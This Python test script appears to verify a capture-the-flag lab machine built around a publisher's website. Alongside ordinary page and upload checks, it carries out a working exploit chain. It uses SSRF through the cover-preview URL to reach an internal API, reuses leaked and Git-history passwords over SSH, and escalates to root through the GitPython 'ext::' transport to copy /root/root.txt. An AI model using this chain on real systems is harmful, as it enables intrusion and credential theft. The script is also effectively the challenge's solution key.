#!/usr/bin/env python3
"""Non-destructive tests from an independent Docker network peer."""
import json
import os
import re
import subprocess
import socket
import urllib.error
import urllib.parse
import urllib.request

HOST = os.environ.get("TARGET_HOST", "editorial-target")
BASE = "http://" + HOST
EXPECTED_WEB_FLAG = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]

def get(path):
    with urllib.request.urlopen(BASE + path, timeout=6) as res:
        assert res.status == 200
        return res.read()

def preview(url):
    data = urllib.parse.urlencode({"bookurl": url}).encode("utf-8")
    with urllib.request.urlopen(BASE + "/upload-cover", data=data, timeout=8) as res:
        assert res.status == 200
        return res.read().decode("utf-8").strip()

home_html = get("/").decode()
assert "Editorial Tiempo Arriba" in home_html
assert 'role="search"' in home_html and 'name="q"' in home_html
assert 'action="/newsletter"' in home_html and "News from the editorial" in home_html
with urllib.request.urlopen(BASE + "/?q=poetry", timeout=8) as response:
    assert response.status == 200 and b"Search is not available" in response.read()
newsletter_req = urllib.request.Request(
    BASE + "/newsletter",
    data=urllib.parse.urlencode({"email": "reader@example.org"}).encode(),
    method="POST",
)
with urllib.request.urlopen(newsletter_req, timeout=8) as response:
    assert response.status == 200 and b"Newsletter delivery is not connected" in response.read()
about_html = get("/about")
assert b"ideas" in about_html
assert b"submissions@editorial.test" in about_html
assert b"mailto:submissions@editorial.test" in about_html
for path in ("/", "/about", "/upload", "/submission-status", "/static/site.css", "/static/cover-placeholder.svg"):
    assert get(path), path
upload_html = get("/upload").decode()
assert 'name="bookurl"' in upload_html
assert 'accept="image/jpeg,image/png"' in upload_html
assert 'id="preview-status"' in upload_html
assert "function clearCoverPreview()" in upload_html
assert "coverUrl.addEventListener('input',clearCoverPreview)" in upload_html
assert "coverFile.addEventListener('change',clearCoverPreview)" in upload_html
assert "const requestRevision=coverRevision" in upload_html
assert "if(requestRevision!==coverRevision)return" in upload_html
assert "coverImage.addEventListener('error'" in upload_html
print("PASS: cover preview state is invalidated when the URL or selected file changes", flush=True)
assert b"ideas" in get("/about")
assert json.loads(get("/healthz"))["status"] == "ok"
with socket.create_connection((HOST, 22), timeout=5) as connection:
    assert connection.recv(32).startswith(b"SSH-2.0-")
print("PASS: original page inventory, search/newsletter responses, contact route and static assets", flush=True)

# Normal business test, separate from the intentionally vulnerable cover-preview path.
submission_form = urllib.parse.urlencode({
    "bookname": "The Quiet Lantern",
    "description": "A complete manuscript for the editorial review team.",
    "why": "Independent publishing and new voices",
    "email": "writer@example.org",
    "phone": "+1 555 0180",
}).encode()
with urllib.request.urlopen(BASE + "/upload", data=submission_form, timeout=8) as response:
    assert response.status == 200, response.status
    assert "/submission-status?receipt=" in response.geturl()
    receipt_url = response.geturl()
    assert b"The Quiet Lantern" in response.read()
assert b"The Quiet Lantern" in get(urllib.parse.urlsplit(receipt_url).path + "?" + urllib.parse.urlsplit(receipt_url).query)
bad_form = urllib.parse.urlencode({"bookname": "Draft Title", "description": "x", "email": "bad"}).encode()
try:
    urllib.request.urlopen(BASE + "/upload", data=bad_form, timeout=8)
except urllib.error.HTTPError as err:
    assert err.code == 422, err.code
    assert b'value="Draft Title"' in err.read(), "Validation error should preserve the entered title"
else:
    raise AssertionError("Invalid editorial submissions must be rejected")
unknown_receipt = get("/submission-status?receipt=" + "f" * 32)
assert b"No submission was found" in unknown_receipt
malformed_receipt = get("/submission-status?receipt=not-a-receipt")
assert b"That receipt ID is not valid" in malformed_receipt
print("PASS: stored manuscript submission, private receipt lookup and input validation", flush=True)

# Direct file uploads must work even when the author skips the preview button.
import base64
boundary = b"----editorial-normal-cover-test"
fields = {
    "bookname": "Watercolour Days",
    "description": "An illustrated manuscript for the editing team.",
    "email": "painter@example.org",
    "why": "Small creative publisher",
}
parts = []
for name, value in fields.items():
    parts.append(b"--" + boundary + b"\r\n" +
                 ('Content-Disposition: form-data; name="' + name + '"\r\n\r\n').encode() +
                 value.encode() + b"\r\n")
one_pixel_png = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVQIHWP4z8DwHwAFgAI/ScL/nQAAAABJRU5ErkJggg=="
)
parts.append(b"--" + boundary + b"\r\n" +
             b'Content-Disposition: form-data; name="bookfile"; filename="cover.png"\r\n' +
             b"Content-Type: image/png\r\n\r\n" + one_pixel_png + b"\r\n")
parts.append(b"--" + boundary + b"--\r\n")
upload_req = urllib.request.Request(
    BASE + "/upload", data=b"".join(parts),
    headers={"Content-Type": "multipart/form-data; boundary=" + boundary.decode()},
)
with urllib.request.urlopen(upload_req, timeout=8) as result:
    receipt_html = result.read()
    assert result.status == 200 and b"Watercolour Days" in receipt_html
    image_link = re.search(rb'src="(/static/uploads/[0-9a-f]{32})"', receipt_html)
    assert image_link, "Submitted file was not stored or linked to receipt"
    assert get(image_link.group(1).decode()).startswith(b"\x89PNG\r\n\x1a\n")
print("PASS: direct cover file upload and saved receipt cover", flush=True)


# File-based preview accepts actual image bytes and rejects arbitrary files.
def multipart_cover_preview(filename, payload, content_type):
    preview_boundary = b"----editorial-cover-preview-check"
    body = (
        b"--" + preview_boundary + b"\r\n" +
        ('Content-Disposition: form-data; name="bookfile"; filename="' + filename + '"\r\n').encode() +
        ("Content-Type: " + content_type + "\r\n\r\n").encode() +
        payload + b"\r\n--" + preview_boundary + b"--\r\n"
    )
    req = urllib.request.Request(
        BASE + "/upload-cover", data=body,
        headers={"Content-Type": "multipart/form-data; boundary=" + preview_boundary.decode()},
    )
    with urllib.request.urlopen(req, timeout=8) as response:
        return response.read().decode().strip()

good_preview = multipart_cover_preview("preview.png", one_pixel_png, "image/png")
assert re.fullmatch(r"/static/uploads/[0-9a-f]{32}", good_preview), good_preview
assert get(good_preview).startswith(b"\x89PNG\r\n\x1a\n")
bad_preview = multipart_cover_preview("notes.txt", b"not an image", "text/plain")
assert bad_preview == "/static/cover-placeholder.svg", bad_preview
print("PASS: normal file preview accepts JPEG/PNG and rejects non-image uploads", flush=True)





try:
    socket.create_connection((HOST, 5000), timeout=2)
except OSError:
    pass
else:
    raise AssertionError("Loopback API exposed on external network")
try:
    get("/api/latest/metadata")
except urllib.error.HTTPError as e:
    assert e.code == 404
else:
    raise AssertionError("Private API is served on the public site")
print("PASS: internal API is unreachable directly", flush=True)

assert "placeholder" in preview("http://127.0.0.1:4999/")
path = preview("http://127.0.0.1:5000/")
assert path.startswith("/static/uploads/"), path
response = json.loads(get(path))
assert response["service"] == "Editorial API"
assert "/api/latest/metadata/messages/authors" in response["links"]
assert "/api/latest/metadata/messages/cover-review" in response["links"]
path2 = preview("http://127.0.0.1:5000/api/latest/metadata")
assert path2.startswith("/static/uploads/")
metadata = json.loads(get(path2))
assert "/api/latest/metadata/messages/authors" in metadata["routes"]
assert "/api/latest/metadata/messages/cover-review" in metadata["routes"]
web_message_path = preview("http://127.0.0.1:5000/api/latest/metadata/messages/cover-review")
web_message = json.loads(get(web_message_path))
assert EXPECTED_WEB_FLAG in web_message["messages"][0]["body"], web_message
print("PASS: SSRF retrieves the exact internal Web-stage Flag from the cover review record", flush=True)
print("PASS: genuine SSRF with outbound local HTTP, stored response bytes and API discovery", flush=True)

# The leaked onboarding password must work against the actual SSH server.
msg_path = preview("http://127.0.0.1:5000/api/latest/metadata/messages/authors")
message = json.loads(get(msg_path))["messages"][0]["body"]
password_match = re.search(r"Temporary password: ([^\s.]+)", message)
assert password_match, "Internal API no longer exposes onboarding information"
env = os.environ.copy()
env["SSHPASS"] = password_match.group(1)
ssh_result = subprocess.run([
    "sshpass", "-e", "ssh", "-T",
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "PreferredAuthentications=password",
    "-o", "PubkeyAuthentication=no",
    "-o", "ConnectTimeout=5",
    "dev@" + HOST,
    "id -un; cat /home/dev/user.txt; git -C /home/dev/apps rev-list --count HEAD",
], capture_output=True, text=True, env=env, timeout=15)
assert ssh_result.returncode == 0, (ssh_result.stdout, ssh_result.stderr)
assert ssh_result.stdout.splitlines() == ["dev", EXPECTED_USER_FLAG, "2"], ssh_result.stdout
print("PASS: private API onboarding information authenticates to SSH and retrieves User flag", flush=True)

# Continue as an outside player: the second account comes from an actual
# historical Git commit, not a hard-coded CI password.
def ssh_as(username, password, command):
    local_env = os.environ.copy()
    local_env["SSHPASS"] = password
    return subprocess.run([
        "sshpass", "-e", "ssh", "-T",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "ConnectTimeout=5",
        username + "@" + HOST,
        command,
    ], capture_output=True, text=True, timeout=18, env=local_env)

history = ssh_as("dev", env["SSHPASS"], "git -C /home/dev/apps show HEAD~1:api_notes.py")
assert history.returncode == 0, (history.stdout, history.stderr)
prod_credential = re.search(r'production_password\s*=\s*"([^"]+)"', history.stdout)
assert prod_credential, "Previous Git commit does not contain the ops credential"
prod = ssh_as("prod", prod_credential.group(1), "id -un; sudo -n -l")
assert prod.returncode == 0 and "prod" in prod.stdout, (prod.stdout, prod.stderr)
assert "clone_prod_change.py" in prod.stdout, (prod.stdout, prod.stderr)
assert ssh_as("prod", prod_credential.group(1), "test -r /root/root.txt").returncode != 0, "Prod can read Root Flag without exploiting GitPython"
print("PASS: real Git history credential reuse, prod SSH and restricted sudo allowance", flush=True)

# The native GitPython/Git helper is intentionally exercised on the isolated
# challenge target. A marker owned by UID 0 confirms native privilege context.
probe = ssh_as(
    "prod", prod_credential.group(1),
    "sudo -n /usr/local/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::touch /tmp/editorial-gitpython-root-check'",
)
proof = ssh_as("prod", prod_credential.group(1), "stat -c %u /tmp/editorial-gitpython-root-check")
assert proof.returncode == 0 and proof.stdout.strip() == "0", (probe.stderr, proof.stderr, proof.stdout)
print("PASS: genuine GitPython clone transport executes as UID 0 through limited sudo", flush=True)

# Finally obtain the per-instance root answer using the same actual Git
# remote-ext path as the UID0 proof; never use Docker exec to read it.
for remote in (
    "ext::cp /root/root.txt /tmp/editorial-gitpython-root-answer",
    "ext::chmod 0644 /tmp/editorial-gitpython-root-answer",
):
    ssh_as(
        "prod", prod_credential.group(1),
        "sudo -n /usr/local/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py '" + remote + "'",
    )
answer = ssh_as("prod", prod_credential.group(1), "cat /tmp/editorial-gitpython-root-answer")
assert answer.returncode == 0 and answer.stdout.strip() == EXPECTED_ROOT_FLAG, (answer.stdout, answer.stderr)
print("PASS: real GitPython remote-ext privilege escalation recovers the private CI Root Flag", flush=True)
